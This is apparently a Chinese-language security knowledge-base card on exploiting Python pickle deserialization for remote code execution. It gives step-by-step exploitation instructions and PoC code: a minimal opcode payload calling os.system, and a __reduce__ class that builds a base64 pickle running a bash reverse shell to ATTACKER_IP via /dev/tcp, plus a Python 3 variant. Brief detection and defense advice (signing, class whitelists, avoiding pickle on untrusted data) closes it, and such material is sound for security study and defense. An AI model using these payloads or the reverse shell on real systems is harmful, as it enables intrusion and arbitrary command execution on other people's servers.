---
id: web-python-deserialization-pickle-reduce-payload-generator-opcode
title: pickle 反序列化基础 payload 构造：__reduce__ 返回 (os.popen, (cmd,)) 生成恶意 pickle，或协议 0 GLOBAL/REDUCE 最小 opcode 载荷 cos system
type: scenario
domain: web
path: web/python/deserialization
technique: pickle-reduce-payload-generator-and-opcode
tags:
- python
- pickle
- deserialization
- reduce
- opcode
- rce
- payload
cve: []
severity: critical
confidence: high
status: verified
created: '2026-12-22'
updated: '2026-12-22'
verification:
  verified_by: verifier-V1541
  verified_at: '2026-12-22T16:42:52+08:00'
  notes: 已对照原文核对：__reduce__ 返回 (os.popen,(cmd,)) 生成器、cPickle.dumps+base64、协议 0 cos system 最小 opcode 载荷均出自原文，回连地址已替换为占位符；Python 3 等价写法为通用补充；dedup top 候选均为具体入口/黑名单/SSTI 场景卡，非同链
url: /docs/web/python/deserialization/web-python-deserialization-pickle-reduce-payload-generator-opcode/
draft: false
kb_aliases:
- pickle payload 生成
- pickle __reduce__ 构造
- pickle.loads RCE
- pickle opcode payload
- cos system payload
- cPickle dumps base64
- pickle 反序列化基础利用
---

## 一句话结论

只要应用对不可信数据调用 `pickle.loads`/`pickle.load`（或 `cPickle.*`、`shelve.open`、`marshal.load`），攻击者就能在反序列化时执行命令：用 `__reduce__` 定义「重建该对象时调用谁、参数是什么」——`return (os.popen, (cmd,))`，`cPickle.dumps` 后 base64 输出即得 payload；也可以不写类，直接用协议 0 的 GLOBAL/REDUCE opcode 拼出最小载荷 `b"cos\nsystem\n(S'id'\ntR."`，`pickle.loads` 瞬间执行 `os.system('id')`。

## 原理

- pickle 的反序列化不是「读数据」，而是「按数据里的指令重建对象」：流中的 opcode 可以指定任意可导入模块的函数并调用它。
- **__reduce__ 路径**：pickle 文档说明，对象可以提供 `__reduce__()` 方法决定如何被 pickle，它返回字符串或元组。返回 `(callable, args_tuple)` 时，反序列化重建该对象就会执行 `callable(*args)`；返回 `(os.popen, (cmd,))` 即调用 `os.popen(cmd)`。用 `cPickle.dumps(恶意对象)` 序列化这个类实例（本身不需要真的执行任何东西），再 base64 传输，服务端 `cPickle.loads(base64.b64decode(...))` 时触发。
- **协议 0 手写 opcode 路径**（不依赖 Python 版本/类定义）：
  - `c<module>\n<name>\n`（GLOBAL）：把 `module.name` 压栈，等价 `getattr(import(module), name)`；`cos\nsystem\n` 即 `os.system`（`posix.system` 同效）。
  - `S'...'\n`（STRING）：压入字符串参数；`t`（TUPLE）：把栈顶若干项组成元组；`R`（REDUCE）：调用栈上的可调用对象。
  - 因此 `b"cos\nsystem\n(S'id'\ntR."` = 调用 `os.system('id')`。`marshal.load/loads` 同样按字节码对象重建、`shelve.open` 底层是 pickle，均属同一类入口。
- 为什么成立：pickle 格式在设计上允许任意全局函数引用与调用（没有类型白名单），`__reduce__` 只是把这个能力暴露给了 Python 对象；任何不可信输入进入 `loads` 都等价于任意代码执行。base64/加密只是传输编码，不构成防护。

## 触发条件

- 应用对攻击者可控的数据调用 `pickle.loads`/`pickle.load`/`pickle.Unpickler`/`cPickle.*`/`shelve.open`/`marshal.load(s)`；
- 数据来源可为 cookie、token、缓存、队列、文件、socket、上传内容等；
- 没有签名校验、类型白名单或 RestrictedUnpickler 限制。

## 利用步骤

1. 定位 pickle sink：搜索 `pickle.loads`、`pickle.load`、`cPickle.loads`、`shelve.open`、`marshal.load` 等，确认输入可控。
2. 最小验证：直接发送 `b"cos\nsystem\n(S'id'\ntR."`（或 `cposix\nsystem\n...`），看是否执行。
3. 需要反弹 shell / 自定义命令时用 `__reduce__` 生成器：定义 `__reduce__` 返回 `(os.popen, (cmd,))`，`cPickle.dumps` 后 base64。
4. 把 payload 放到可控入口（cookie/参数/文件/队列消息）触发反序列化。
5. 若目标有黑名单/长度限制，改用其它 gadget 或手工 opcode（见关联卡）。

## PoC

```python
# 1) 协议 0 最小 opcode 载荷：等价 os.system('id')
import pickle
pickle.loads(b"cos\nsystem\n(S'id'\ntR.")

# 2) __reduce__ 生成器（Python 2 写法，原文示例）
import cPickle
import base64

class MMM(object):
    def __reduce__(self):
        import os
        s = "/bin/bash -i >& /dev/tcp/ATTACKER_IP/12345 0>&1"
        return (os.popen, (s,))

print base64.b64encode(cPickle.dumps(MMM()))

# 3) 服务端侧等价触发
cPickle.loads(base64.b64decode(s))
```

```python
# Python 3 等价生成器
import pickle, base64, os
class MMM(object):
    def __reduce__(self):
        return (os.system, ("id",))
print(base64.b64encode(pickle.dumps(MMM())).decode())
```

## 变体与关联

- pickle 反序列化各入口场景卡（cookie、token、缓存、队列、文件等）：见 `web/python/deserialization` 目录索引。
- 黑名单绕过（禁用 os/sys/system/popen 时）：[[web-python-deserialization-pickle-blacklist-eval-pty-spawn]]、[[web-python-deserialization-pickle-blacklist-miss-subprocess-run-opcode]]、[[web-python-deserialization-pickle-vs-string-escape-waf-bypass]]
- 不用 `__reduce__` 的 opcode 原语：[[web-python-deserialization-pker-opcode-primitives]]、[[web-python-deserialization-pickle-reduce-render-template-ssti]]
- marshal 路径：[[web-python-deserialization-pickle-marshal-functiontype-code-exec]]
- 审计侧危险函数清单：[[code-analysis-source-audit-python-command-exec-sink-inventory]]

## 检测与防御

- 检测：搜索代码中的 pickle/marshal/shelve 反序列化 sink；流量侧关注 base64 解码后含 `c<module>\n`、`R.`、`\x80\x0` 等 pickle opcode 特征，以及 `__reduce__`、`os.system`、`subprocess` 等字样的 pickle 载荷。
- 防御：不要对不可信数据使用 pickle/marshal；用 JSON/XML 等无代码执行语义的格式（原文开发建议）；必须用时加 HMAC 签名与类型白名单（`pickle.Unpickler.find_class` 白名单 / RestrictedUnpickler）；`shelve` 文件与 `marshal` 数据同样不可信；服务最小权限运行。
